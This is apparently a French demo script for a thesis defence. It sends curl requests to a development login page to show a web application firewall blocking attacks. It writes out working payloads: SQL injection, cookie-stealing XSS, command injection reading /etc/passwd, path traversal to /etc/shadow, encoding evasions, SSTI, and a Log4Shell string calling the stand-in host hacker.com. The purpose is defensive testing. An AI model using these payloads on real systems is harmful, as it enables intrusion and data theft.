# 🐝 BeeWAF — Script de Démonstration (Soutenance)

**Cible de la démo :** `http://dev.idts.dpc.com.tn/login`
**Objectif :** Montrer au jury la réaction du WAF face à différents types de menaces complexes. Le WAF doit retourner une erreur `403 Forbidden` (ou bloquer la connexion) lors d'une attaque, et laisser passer le trafic normal.

---

## 🟢 1. Trafic Légitime (La base de référence)
*L'objectif est de montrer que le WAF ne bloque pas les vrais utilisateurs (pas de faux positifs).*

**Requête GET simple (Page de login) :**
```bash
curl -s -X GET http://dev.idts.dpc.com.tn/login
echo ""
```

**Requête POST légitime (Tentative de connexion normale) :**
```bash
curl -s -X POST http://dev.idts.dpc.com.tn/login \
  -H "Content-Type: application/json" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
  -d '{"username": "baha.admin", "password": "MySecretPassword123!"}'
echo ""
```

---

## 🔴 2. Attaques Classiques (OWASP Top 10)
*Montre l'efficacité du moteur de règles Regex (plus de 2500 signatures).*

**A. Injection SQL (SQLi) classique dans le JSON :**
```bash
curl -s -X POST http://dev.idts.dpc.com.tn/login \
  -H "Content-Type: application/json" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
  -d '{"username": "admin'\'' OR 1=1--", "password": "xxx"}'
echo ""
```

**B. Injection SQL (Blind/Time-Based) :**
```bash
curl -s -X POST http://dev.idts.dpc.com.tn/login \
  -H "Content-Type: application/json" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
  -d '{"username": "admin", "password": "1\'; WAITFOR DELAY '\''0:0:5'\''--"}'
echo ""
```

**C. Cross-Site Scripting (XSS) :**
```bash
curl -s -X POST http://dev.idts.dpc.com.tn/login \
  -H "Content-Type: application/json" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
  -d '{"username": "<script>alert(document.cookie)</script>", "password": "xxx"}'
echo ""
```

**D. Injection de Commandes OS (CMDi) :**
```bash
curl -s -X POST http://dev.idts.dpc.com.tn/login \
  -H "Content-Type: application/json" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
  -d '{"username": "admin; cat /etc/passwd", "password": "xxx"}'
echo ""
```

**E. Path Traversal / Local File Inclusion (LFI) :**
```bash
curl -s -X GET "http://dev.idts.dpc.com.tn/login?redirect=../../../../etc/shadow" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
echo ""
```

---

## 🟠 3. Techniques d'Évasion et Obfuscation
*C'est la partie la plus impressionnante. Montrez comment l'attaquant essaie de cacher son attaque, et comment votre "Evasion Detector" à 18 couches la démasque.*

**A. URL Encode multiple (pour cacher un `<script>`) :**
*(L'attaquant encode les caractères spéciaux pour bypasser les WAF traditionnels)*
```bash
curl -s -X GET "http://dev.idts.dpc.com.tn/login?user=%253Cscript%253Ealert(1)%253C%252Fscript%253E" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"
echo ""
```

**B. Hex & Octal Encoding (Shellcode) :**
```bash
curl -s -X POST http://dev.idts.dpc.com.tn/login \
  -H "Content-Type: application/json" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
  -d '{"username": "\x3c\x73\x63\x72\x69\x70\x74\x3e", "password": "xxx"}'
echo ""
```

**C. Payload SQLi avec commentaires (Bypass Space) :**
```bash
curl -s -X POST http://dev.idts.dpc.com.tn/login \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
  -d 'username=admin%27/**/UNION/**/SELECT/**/password/**/FROM/**/users--'
echo ""
```

---

## 🟣 4. Patches Virtuels (Zero-Day publiques)
*Montrez que le WAF protège contre des vulnérabilités critiques connues mondialement sans toucher au code de l'application IDTS.*

**A. Log4Shell (CVE-2021-44228) dans un Header :**
*Très courant : l'attaquant met le payload dans l'User-Agent.*
```bash
curl -s -X GET http://dev.idts.dpc.com.tn/login \
  -H "User-Agent: ${jndi:ldap://hacker.com/Exploit}"
echo ""
```

**B. Server-Side Template Injection (SSTI) :**
```bash
curl -s -X POST http://dev.idts.dpc.com.tn/login \
  -H "Content-Type: application/json" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
  -d '{"username": "{{7 * 7}}", "password": "${Runtime.getRuntime().exec(\"id\")}"}'
echo ""
```

---

## 🟡 5. Reconnaissance et Threat Intelligence
*Montrez que le WAF détecte les outils de piratage automatisés.*

**A. Bloquer un Scanner de Vulnérabilité (Nikto) :**
```bash
curl -s -X GET http://dev.idts.dpc.com.tn/login \
  -H "User-Agent: Mozilla/5.00 (Nikto/2.1.6) (Evasions:None) (Test:Port Check)"
echo ""
```

**B. Bloquer Sqlmap (Outil d'injection SQL automatisé) :**
```bash
curl -s -X GET http://dev.idts.dpc.com.tn/login \
  -H "User-Agent: sqlmap/1.5.8#stable (https://sqlmap.org)"
echo ""
```

---

## 🔵 6. Intelligence Artificielle et Zero-Day Detector
*L'objectif est d'envoyer un code "extraterrestre" qui ne matche aucune regex précise, mais que l'IA (Machine Learning) ou l'analyseur d'Entropie rejette car son format est statistiquement anormal.*

**A. Payload à très haute entropie (Full caractères spéciaux) :**
```bash
curl -s -X POST http://dev.idts.dpc.com.tn/login \
  -H "Content-Type: application/json" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
  -d '{"username": "admin", "password": "<>?{}|)(*&^%$#@!;:.,~`][=-+"}'
echo ""
```

**B. Polyglotte (Code valide dans plusieurs langages) :**
*(Le zero-day detector va capter la densité et le pattern)*
```bash
curl -s -X POST http://dev.idts.dpc.com.tn/login \
  -H "Content-Type: application/json" \
  -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64)" \
  -d '{"username": "jaVasCript:/*-/*`/*\`/*'\''/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e", "password": "123"}'
echo ""
```

---
💡 **Astuce Démo :** N'hésitez pas à ouvrir deux fenêtres de terminal à l'écran :
1. L'une où vous lancez ces commandes `curl` (Le Hacker).
2. L'autre connectée au Master où vous affichez les logs en temps réel pour montrer la ligne exacte de blocage de BeeWAF et le tag OWASP généré.
`( Commande : kubectl logs -f -l app=beewaf -n beewaf | grep blocked )`
